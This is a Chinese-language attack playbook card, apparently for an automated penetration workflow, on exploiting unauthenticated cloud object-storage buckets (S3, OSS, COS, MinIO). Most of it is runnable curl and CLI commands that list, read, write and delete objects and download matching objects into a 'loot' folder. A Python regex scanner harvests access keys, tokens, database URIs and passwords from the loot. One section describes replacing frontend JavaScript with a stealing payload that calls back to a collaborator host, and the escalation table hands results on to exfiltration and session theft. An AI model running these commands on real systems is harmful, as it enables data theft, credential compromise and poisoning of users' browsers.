---
name: object-storage-unauth
aliases: ["桶能直接列目录", "oss地址能匿名读", "返回xml不是网页", "能不能往桶里写文件", "minio控制台没密码"]
description: >-
  oss / s3 / cos / obs / minio 桶能直连时用。触发：响应头出现 `x-amz-*`、`x-oss-*`、`x-cos-*`、`x-obs-*`、
  `Server: AmazonS3` / `tencent-cos` / `MinIO`；域名是 `oss.`/`s3.`/`files.`/`img.`/`r2.` 或 `*.aliyuncs.com`；
  前端 JS 里出现 `bucket`、`accessKeyId`、`policy`、`Signature`；接口回的是 **XML** 不是站点 HTML。
  产出：list / read / write / delete **四个独立结论**，桶内高价值产物与凭据，或"桶封死"的证据。
group: file
chain_stage: ② 互联网资产权限·对象存储
absorbed:
  - oss-bucket-exploit / object-storage-exposure
  - anonymous-object-storage-access / upload-service-and-bucket-mining
version: 1.0.0
---
# 对象存储未授权（四动词分别判）

## 一、触发信号
- 响应头出现 `x-amz-request-id`、`x-oss-request-id`、`x-cos-request-id`、`x-obs-request-id`；`Server: AmazonS3`/`MinIO`/`tencent-cos`。
- 域名命中 `oss.` `s3.` `files.` `img.` `cdn.` `r2.` `static.`，或 `*.aliyuncs.com`、`*.myqcloud.com`、`*.myhuaweicloud.com`。
- 上传回的文件 URL 直接就是桶域名（`https://bucket.oss-cn-hangzhou.aliyuncs.com/2026/05/x.jpg`）。
- 前端 JS / 小程序配置里出现 `bucket`、`region`、`accessKeyId`、`policy`、`signature`、`securityToken`。
- 访问某路径返回 **XML**（`<Error><Code>AccessDenied</Code>` / `<ListBucketResult>`）而不是站点 HTML/JSON。
- 源站端口上跑着 MinIO：`:9000` 是 S3 API、`:9001` 是 Console，两者常只暴露一个。

## 二、判据（四动词分开判，绝不合并）

| 结论 | 门槛 | 记什么 |
|---|---|---|
| `oss-list-confirmed` | `GET /<bucket>/`（**path 式优先**）或 `?list-type=2` 回 200，body 是 `<ListBucketResult>` 且含 **≥1 个 `<Key>`**；再取一次记下 `<IsTruncated>` | bucket 名 + Key 条数 + 是否 `IsTruncated=false`（false 表示已全量） |
| `oss-read-confirmed` | `GET /<prefix>/<bucket>/<key>` 回 200，且**文件魔数匹配**：`ffd8ff` jpg、`89504e47` png、`504b0304` zip、`25504446` pdf、`1f8b08` gzip | key 路径 + 大小 + 魔数 4 字节 |
| `oss-write-confirmed` | `PUT` 唯一标记 → 200/204，**且重新 list 出现该 key**，`DELETE` 后重新 list 消失（三步闭环，缺 re-list 不算写） | 标记 key + PUT 码 + re-list 前后条数 |
| `oss-delete-confirmed` | `DELETE` **自建** key → 204 且重新 list 消失 | 只对自建对象测，绝不删他人对象 |
| `oss-hint` | 403 带 `<BucketName>`、`x-amz-bucket-region` 头、`<Code>NoSuchBucket</Code>`、ACL/policy 端点可读；无 Key | 原始 XML 片段 |
| `false-positive` | Console 是 SPA（`/`、`/.git/HEAD`、`/actuator/env` 全 200 同 body）；把 403 当"桶存在"；CDN 回的是源站 HTML | body hash 相同这条证据 |

两条硬规矩：① **403 `AccessDenied` 不证明桶存在**——匿名访问不存在的桶与存在的桶返回同一 body；只有 `200 + <ListBucketResult>` 才算桶在。② PUT 回 200 不等于可写——必须 re-list 验证。

## 三、命令
### 3.1 定性（三条：是不是存储 / 是不是源站 / 是不是 SPA）
```bash
curl -skI "<TARGET>/" | grep -iE 'x-amz|x-oss|x-cos|x-obs|server|bucket|content-type'
curl -sk "<TARGET>/" | head -c 400                       # XML = 存储；HTML = 应用/SPA
dig +short <HOST> | head; curl -sk -o /dev/null -w '%{http_code}\n' "http://<ORIGIN_IP>/"
```

### 3.2 四动词一套（curl，全云通用，含闭环）
```bash
BUCKET="<BUCKET>"; BASE="<TARGET>"; MK="tgs-$(date +%s)-probe.txt"
curl -sk -o l1.xml -w 'path : %{http_code} %{size_download}\n' "$BASE/$BUCKET/"
curl -sk -o l2.xml -w 'query: %{http_code} %{size_download}\n' "$BASE/$BUCKET?list-type=2"
grep -c '<Key>' l1.xml l2.xml                            # list 判据：≥1
curl -sk -o /tmp/o "$BASE/$BUCKET/<KEY>"; xxd -l 8 /tmp/o # read 判据：魔数匹配
curl -sk -X PUT --data-binary "TGSEC-$MK" -o /dev/null -w 'put : %{http_code}\n' "$BASE/$BUCKET/$MK"
curl -sk "$BASE/$BUCKET/" | grep -c "$MK"                # 必须 +1（否则不是写权限）
curl -sk -X DELETE -o /dev/null -w 'del : %{http_code}\n' "$BASE/$BUCKET/$MK"
curl -sk "$BASE/$BUCKET/" | grep -c "$MK"                # 必须 0（清掉自己的标记）
```
`?list-type=2` 被边缘/WAF 掐连接时，**path 式 `GET /<bucket>/` 往往照过**（query 是被拦的那部分）；两种都试过再下结论。

### 3.3 工具版（各云一条，匿名）
```bash
aws --no-verify-ssl s3 ls "s3://$BUCKET" --no-sign-request --endpoint-url "$BASE"
aws s3 sync "s3://$BUCKET" ./loot --no-sign-request --endpoint-url "$BASE" --exclude '*probe*'
ossutil ls "oss://$BUCKET" -e "$(echo $BASE|sed 's#https\?://##')" --anonymous
coscli ls "cos://$BUCKET" -c ~/.cos.yaml                # 先建空 config，走匿名
mc alias set tgs "$BASE" "" "" --api S3v4 && mc ls -r "tgs/$BUCKET"
rclone ls --s3-provider Minio --s3-endpoint "$BASE" --s3-no-check-bucket :s3:$BUCKET
```

### 3.4 列举成功的判据怎么读
```bash
curl -sk "$BASE/$BUCKET/?list-type=2&max-keys=1000" > list.xml
grep -oE '<Name>[^<]+|<IsTruncated>[^<]+|<NextContinuationToken>[^<]+' list.xml | head
grep -oE '<Key>[^<]+' list.xml | sed 's/<Key>//' > keys.txt; wc -l keys.txt
# 翻页：v2 用 token，v1 用 marker
TOK=$(grep -oP '(?<=<NextContinuationToken>)[^<]+' list.xml | head -1)
[ -n "$TOK" ] && curl -sk "$BASE/$BUCKET/?list-type=2&continuation-token=$TOK" >> list.xml
```
`IsTruncated=false` 就是**整个桶都在手上**，不要再假设"后面还有更多"；`<Owner><ID>` 能给出桶主的云账号 ID（写进报告，是归属证据）。

### 3.5 桶内高价值产物（按 key 名筛，不整桶下载）
```bash
grep -aiE '\.(env|ini|ya?ml|properties|json|xml|sql|gz|zip|bak|tar|7z|pem|key|p12|jks|kdbx)$|\.git/|\.aws/|credential|backup|dump' keys.txt > hits.txt
grep -aiE 'cmd[_-]?|shell|webshell|\.jsp$|\.jspx$|\.war$|\.php$|\.aspx?$' keys.txt >> hits.txt   # 上一个攻击者的马
grep -aiE 'terraform\.tfstate|\.har$|config\.json|id_rsa|token|secret|member|user' keys.txt >> hits.txt
sort -u hits.txt -o hits.txt; wc -l hits.txt
mkdir -p loot; while read k; do curl -sk -o "loot/$(echo "$k"|tr '/' '_')" "$BASE/$BUCKET/$k"; done < hits.txt
```
桶里的马（`.jsp/.php/cmd_*`）= 已经有人来过，**原样记录，不执行、不清理**。

### 3.6 从产物里提凭据（四类正则，一次扫完）
```bash
python3 - <<'PY'
import re,glob
pat=re.compile(rb'(AKIA[0-9A-Z]{16}|LTAI[0-9A-Za-z]{12,20}|AKID[0-9A-Za-z]{13,32}'
  rb'|eyJ[A-Za-z0-9_-]{10,}\.[A-Za-z0-9_-]{10,}\.[A-Za-z0-9_-]{10,}'
  rb'|(?:mysql|redis|mongodb(?:\+srv)?|postgres(?:ql)?|jdbc:[a-z]+)://[^\s"\'<>]{6,}'
  rb'|(?:password|passwd|secret|accessKey|privateKey)[\'"]?\s*[:=]\s*[\'"][^\'"\n]{4,60}[\'"])')
for f in glob.glob('loot/*'):
    for m in sorted(set(pat.findall(open(f,'rb').read()))):
        print(f, m.decode('utf-8','ignore'))
PY
```
`terraform.tfstate` 里必有明文 AK/SK；`.har`/`config.json` 里常有签名 URL 与临时 token；`.sql.gz` 解开直接数行数（数据分，不与权限分混算）。

### 3.7 写权限的落地用法（桶是应用上传目标时 = 投毒原语）
```bash
# ① 先确认应用真的写这个桶：从应用自己的上传接口传一张图，看 key 是否出现在我们能 list 的桶里
curl -sk -X POST "<TARGET>/api/upload" -H 'Cookie: <SESSION>' -F "file=@p.jpg"
curl -sk "$BASE/$BUCKET/?list-type=2&max-keys=5" | grep -o '<Key>[^<]*'
# ② 命中则可覆盖同名 key → 前端资源投毒（被引用的 .js/.html 换成窃取体，加载后回连 <COLLAB>）
# ③ 桶里有 .svg/.html 且同源直出 → 存储型 XSS
```

### 3.8 桶接管与 ACL（只记录，不动真实资产）
```bash
curl -sk "https://<BUCKET>.s3.amazonaws.com/" | grep -o '<Code>[^<]*'      # NoSuchBucket = 名字可抢注
curl -sk "https://<BUCKET>.oss-cn-hangzhou.aliyuncs.com/?acl" | head -c 400
curl -sk "https://<BUCKET>.cos.ap-guangzhou.myqcloud.com/?acl"
```
`NoSuchBucket` 只作为**配置缺陷证据**写进报告；抢注同名桶是对真实资产的额外操作，交给人决策。

## 四、升级路径
| 拿到什么 | 下一步 | 交给谁 |
|---|---|---|
| list 通、只有业务媒体 | 回证应用是否写这里 → 写投毒 / XSS | `upload-getshell`、`exfil` |
| `.env` / `config.json` / `tfstate` 里的 AK/SK | 云控制面（先 `sts get-caller-identity` 验权） | `cloud-k8s` |
| `*.sql.gz` / `dump` 备份 | 解包数行数、取结构化数据量 | `exfil`、`data-quality-verify` |
| 桶内有别人的 `.jsp/.php/cmd_*` | 原样作证据，判断是否已被人用过 | `evidence-index` |
| write 通且被前端引用 | 替换 JS → 会话/凭据窃取 | `exfil` |
| 只有 `403` 与 `NoSuchBucket` | 记配置缺陷，不夸大成"数据泄露" | `report-deliver` |

## 五、常见假阴性
1. **Console 是 SPA**：`/`、`/.git/HEAD`、`/actuator/env` 全 200 且 body 一模一样，被当成"到处可访问"。用 content-type 与 body hash 过滤，只对 **S3 API（回 XML）** 下判断。
2. **只试 `?list-type=2`**：边缘把 query 掐了，连接重置；改 **path 式** `GET /<bucket>/` 才通。
3. **把 403 当"桶不存在/不可列"**：匿名与不存在返回同 body；必须 `200 + <ListBucketResult>`。
4. **PUT 200 就判可写**：CDN/WAF 回的统一成功页也会 200；必须 re-list 看到 key。
5. **只扫 CDN 域名**：MinIO 的 S3 API 在 `:9000`（Console `:9001`），经常没走 443；扫源站端口。
6. **拿测试桶报"全量用户上传泄露"**：桶里可能只有 fixtures，生产媒体在别的桶或别的租户；用应用自己的上传接口回证。

## 六、清理与留痕
- 只删**自己建的标记**（`tgs-<ts>-probe.txt`），跑完立刻删并 re-list 确认；他人 key 一律不动。
- 记录四动词各自的原始请求与 XML 片段（list 的 `Name/IsTruncated/Key 数`、read 的魔数、write 的 PUT+re-list）。
- 产物只取 necessary 的 key（配置/凭据/备份清单），不整桶下载；入库时口令写明文 + `runs/` 证据。

## 七、与相邻卡的分工
本卡只管**桶本身**：四动词、列桶判据、桶内产物与凭据。桶作为应用上传目标时的后缀/解析链 = `upload-getshell`；拿到 AK/SK 之后的云控制面（IAM、K8s、metadata）= `cloud-k8s`；数据体量与导出 = `exfil`；前端被引用的 JS 投毒后的会话窃取 = `exfil`/XSS 链。
